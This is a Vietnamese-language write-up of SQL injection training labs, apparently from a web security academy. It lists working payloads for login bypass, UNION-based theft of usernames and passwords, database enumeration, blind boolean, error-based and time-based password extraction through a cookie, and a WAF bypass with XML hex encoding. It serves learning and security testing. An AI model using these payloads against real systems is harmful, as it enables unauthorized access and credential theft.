<h2 style="color: red;"> Write Up Lap</h2>

### Lab 1. Truy xuất dữ liệu ẩn qua filter
**MỤC TIÊU:** Khiến ứng dụng hiển thị một hoặc nhiều sản phẩm chưa được phát hành. Khi người dùng chọn một danh mục, ứng dụng sẽ thực hiện một truy vấn SQL như sau:
`SELECT * FROM products WHERE category = 'Gifts' AND released = 1`

**Payload:** 
```SQL
Dùng khi chèn trực tiếp lên URL
'+OR+1=1--
```
=> Thành SQL: `SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1`  

**Giải thích:** Ban đầu: category = 'gift'      
Chèn payload: category = 'gift' OR 1=1

- OR 1=1: Luôn TRUE, khiến điều kiện lọc category không còn giới hạn kết quả.
- --: Comment phần SQL phía sau, vô hiệu hóa điều kiện kiểm tra trạng thái phát hành released.
<p align="center">
  <img src="./image/1.png" width="600">
</p>

### Lab 2. Bypass trang login
**MỤC TIÊU:** đăng nhập vào ứng dụng với tư cách administrator user.
- Nếu người dùng nhập username = thinh, pass = 123 => SQL: 
`SELECT * FROM users WHERE username = 'thinh' AND password = '123'`

**Payload:** 
```text
- Chưa biết tên tài khoản:

' OR 1=1 --

- Dùng khi biết trước tên tài khoản: 

administrator'--
```
=> Thành SQL: SELECT * FROM users WHERE username = 'administrator'--' AND password = ''

**Giải thích:** Do biết sẵn tên tk nên administrator'-- và để trống mật khẩu vì -- để bỏ qua mk rồi

- --: Comment phần SQL phía sau, để loại bỏ việc kiểm tra mật khẩu

### Lab 3. UNION xác định số lượng cột được trả về bởi truy vấn.
**MỤC TIÊU:** Xác định số lượng cột được trả về bằng cách thực hiện SQL injection UNION

**Payload:** 
```SQL
Cách 1: Thử đến 4 là server trả lỗi 
  
  category=Accessories'+ORDER+BY+3-- 

Cách 2: 3 Null trả kq, khác 3 null server lỗi

  Accessories'+UNION+SELECT+NULL,NULL,NULL--
```
=> Số lượng cột: 3

### Lab 4. SQL injection UNION, tìm cột chứa văn bản
**MỤC TIÊU:** xác định một cột tương thích với data chuỗi. Trả về một hàng bổ sung chứa giá trị được cung cấp

**Payload:**   
Chèn vào filter: /filter?category=Gifts
```SQL
'+UNION+SELECT+NULL,'chuoi bat ky',NULL--
```

- B1: Xác định số lượng cột trả về: `'+UNION+SELECT+NULL,NULL,NULL--`
- B2: Thử thay thế mỗi null bằng string bất kỳ:
`'+UNION+SELECT+'thinh',NULL,NULL--`
 
-> Nếu lỗi chuyển sang giá trị null tiếp đến khi được
### Lab 5. UNION truy xuất dữ liệu từ các bảng khác

**MỤC TIÊU:** Sử dụng UNION để lấy tất cả username, password sau đó sử dụng thông tin đó để đăng nhập với TK administrator

- **Giả sử:** DB chứa một bảng tên là Users, với các cột là username, password

**Payload:**   
Chèn vào filter: /filter?category=Gifts
```SQL
'+UNION+SELECT+username,+password+FROM+users--
( ' UNION SELECT username, password FROM users-- )
```
- B1: Xác định số lượng cột được trả về bởi truy vấn và cột nào chứa dữ liệu văn bản => có hai cột đều chứa string, bằng cách sử dụng như sau trong tham số category: `'+UNION+SELECT+'ab','de'--`
- B2: Truy xuất nội dung bảng Users: `'+UNION+SELECT+username,+password+FROM+users--`

**Lưu ý:** Do bài này có 2 cột đều string nên mới truy xuất được vậy, but nếu chỉ có **1 cột string** thì sao => **Lab 6**

### Lab 6. UNION truy xuất nhiều giá trị trong một cột duy nhất.

**MỤC TIÊU:** Sử dụng UNION để lấy tất cả username, password sau đó sử dụng thông tin đó để đăng nhập với TK administrator

- **Giả sử:** DB chứa một bảng tên là Users, với các cột là username, password
**Payload:** 
```sql
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```
- B1: Xác định được 2 cột và cột thứ hai trả về data string: `'+UNION+SELECT+NULL,'abc'--`
- B2: Sử dụng payload trên

### Lab 7. Tìm thông tin DB của ORACLE
- ORACLE khác với các DB khác muốn check số lượng cột và cột có trả về string không => Phải sử dụng bảng dual(luôn có trong DB oracle)
```sql
'+UNION+SELECT+'abc',NULL+FROM+dual--
```
**Payload:**
```sql
'+UNION+SELECT+banner,NULL+FROM+v$version--
```
-> chèn Payload vào là lấy đc thông tin

### Lab 8. Tìm Ttin DB của MySQL & Microsoft.
- B1: check được 2 cột db và nhận string: `'+UNION+SELECT+'abc',NULL#`
- B2: Chèn payload vô (cmt là #)

**Payload:**
```sql
'+UNION+SELECT+@@version,NULL#
```
### Lab 9. Liệt kê nội dung DB trên các DB không phải Oracle.
- B1: Kiểm tra có mấy cột nhận string: `'+UNION+SELECT+'abc','def'--`
- B2: `' UNION SELECT table_name,NULL From information_schema.tables--`: lấy list bảng trong DB và tìm tên của bảng chứa ttin login -> bảng users_deymlb
- B3: `' UNION SELECT column_name,NULL From information_schema.columns Where table_name='users_deymlb'--`: Lấy thông tin các column  có trong bảng -> trả ra hai cột username_bcbczt, password_lqjphk   
- B4: `' UNION SELECT username_bcbczt,password_lqjphk From users_deymlb--`: lấy ttin login của tất cả user

**Payload:**
```sql
- Lấy tên các bảng:

'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--

- Thay thế tên bảng: lấy tên các cột trong bảng

'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_abcdef'--

- Thay thế tên bảng và tên cột: lấy thông tin của cột

'+UNION+SELECT+username_abcdef,+password_abcdef+FROM+users_abcdef--
```
### Lab 10. Liệt kê nội dung DB Oracle.
- Giống Lab 9 
**Payload:**
```SQL
- Lấy tên các bảng:

'+UNION+SELECT+table_name,NULL+From+all_tables--

- Thay thế tên bảng: lấy tên các cột trong bảng

'+UNION+SELECT+column_name,NULL+From+all_tab_columns+Where+table_name='USERS_NOHEYA'--

- Thay thế tên bảng và tên cột: lấy thông tin của cột

'+UNION+SELECT+USERNAME_ACUIGJ,PASSWORD_GLRIUP+From+USERS_NOHEYA--

```

### Lab 11. Blind SQL với phản hồi có điều kiện

- Giả sử: Cookie: TrackingId=xyz  

**B1. Kiểm tra lỗ hổng SQLi**
```sql
TrackingId=xyz' AND '1'='1    -> Welcome back
TrackingId=xyz' AND '1'='2    -> Không hthị Welcome Back!
```
-> Kiểm tra một điều kiện boolean đơn lẻ và suy ra kết quả.

**B2. Xác minh điều kiện là đúng**
```sql
1) TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a

=> Nếu có bảng user -> Trả về chữ 'a' đúng => Welcome back => Tồn tại bảng User

2) TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a

=> Trả về 'a' nếu có TK admin
```
**B3. Tìm LENGTH MK**
```sql
1) TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a     :-> Welcome back

1.1) TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>20)='a    :-> ko hthi Welcome
```
1) và 1.1. Để xác định độ dài MK dựa trên response do >20 sai và >19 vẫn đúng => LENGTH(mk) = 20

**B4. BruteForce MK**
- Kiểm tra từng ký tự **a-z,0-9** từ vị trí 1-20

```sql
TrackingId=PVfwE3o6rmLp2QZB' AND (SELECT SUBSTRING(password,$1$,1) FROM users WHERE username='administrator')='$a$
```
Có 2 vị trí $$ trong mã sẽ thay đổi từ 1-20 và a-z,0-9
<p align="center">
  <img src="./image/blin.png" width="600">
</p>
<p align="center">
  <img src="./image/blin1.png" width="600">
</p>
<p align="center">
  <img src="./image/set.png" width="600">
</p>
=> Kết quả: Đánh giấu và sắp xếp thứ tự ta được MK:
<p align="center">
  <img src="./image/mk.png" width="600">
</p>

### Lab 12. SQL injection mù với LỖI điều kiện
- Giả sử DB có bảng users, cột username & password. Bài này web đã k còn trả về tbao: "Welcome" nữa và khi thử đúng/sai không trả về sự khác biệt nào 

- Bài cho ta ttin DB là **ORACLE** nên SELECT phải có bảng đi kèm(dual) & ORACLE SD hàm LENGTH, SUBSTR

**B1. Kiểm tra lỗ hổng SQLi**
```sql
TrackingId=xyz' AND (SELECT CASE WHEN (1=0) THEN TO_CHAR(1/0) ELSE 'a' END FROM dual)='a

1 = 0 -> Không lỗi, 1 = 1 -> Lỗi server
```
**B2. Tìm LENGTH mk**
```sql
TrackingId=xyz' AND (SELECT CASE WHEN (LENGTH(password) > 19) THEN TO_CHAR(1/0) ELSE 'a' END FROM users where username='administrator')='a

>19: lỗi ; >20: ko lỗi => 20 ký tự
```

**B3. Brute force mk**
```sql
TrackingId=xyz' AND (SELECT CASE WHEN (SUBSTR(password,$1$,1) = '$a$') THEN TO_CHAR(1/0) ELSE 'a' END FROM users Where username='administrator')='a
```
- Dùng intruder như bài trc
### Lab 13. Visible error-based SQL injection
- Trong dạng này, có lỗi gì thì server sẽ hiện luôn kết quả lỗi 

=> **Chú ý phải để lỗi chính là do ép kiểu sai thành int**

**B1. Lấy tên TK**
```sql
TrackingId=' AND 1=CAST((SELECT username FROM users) AS int)-

ERROR: more than one row returned by a subquery used as an expression

=> PAYLOAD kia do nó trả về nhiều hàng nên lỗi 
PAYLOAD chuẩn: TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```
Xuất hiện ERROR: invalid input syntax for type integer: "administrator"   
=> Tbao đã tiết lộ tên user đầu tiên 

**B2. Lấy MK**
```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```
Trả về lỗi có pass của user đầu tiên

<h4 style="color: yellow;">Lưu ý: Bài này phải bỏ giá trị của trackingid do vượt quá chiều dài và phải có LIMIT 1 tránh quá nhiều dòng. </h4> 

### Lab 14. SQL injection mù với độ trễ thời gian
- Chỉnh sửa TrackingId cookie thành:
```sql
  TrackingId=x'||pg_sleep(10)--
```
- || toán tử nối, cho phép đặt một biểu thức khác ở bên phải 

### Lab 15. SQL injection mù với độ trễ thời gian và truy xuất thông tin
Bài cho: bảng users, cột username,password và 1 user administrator
- Xác minh xem ứng dụng có phản hồi trong 10s không
```sql
TrackingId=x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--     -> chậm 10s

%3B <-> ; 1=2 : Ko chậm 10s
```
- Tìm Length MK:
```sql
Cookie: TrackingId=5XMXR1gRauCb3HMn'||(SELECT CASE WHEN (LENGTH(password) = 20) THEN pg_sleep(10) ELSE pg_sleep(0) END From users where username='administrator')--
```
=> mk 20 ký tự
- Lấy MK:
```sql
'||(SELECT CASE WHEN (SUBSTRING(password,1,1) = 'a') THEN pg_sleep(5) ELSE pg_sleep(0) END From users where username='administrator')--
```
<p align="center">
  <img src="./image/time sql.png" width="600">
</p>
<p align="center">
  <img src="./image/KQ time SQL.png" width="600">
</p>
### Lab 16 (NỢ CH CÓ BURP PRO)

### Lab 17 (NỢ CH CÓ BURP PRO)

### Lab 18. SQL injection with filter bypass thông qua XML encoding
Bài này các request SELECT sẽ bị WAF chặn lại => Cần mã hóa các request để bypass
<p align="center">
  <img src="./image/xml.png" width="600">
</p>
=> có lỗi ở đoạn code này 

```xml
<storeId>1 UNION SELECT NULL</storeId>      
-> Xác định SL cột
```
=> Tbao hthi: Phát hiện tấn công và request bị block

- Vượt qua WAF: Bôi đen đoạn mã trên -> Extensions > Hackvertor > Encode > dec_entities/hex_entities.

=> Đã vượt qua WAF thành công 

```xml
<storeId>
  <@hex_entities>
      1 UNION SELECT username || '~' || password FROM users
  </@hex_entities>
</storeId>
```
<p align="center">
  <img src="./image/xml1.png" width="600">
</p>
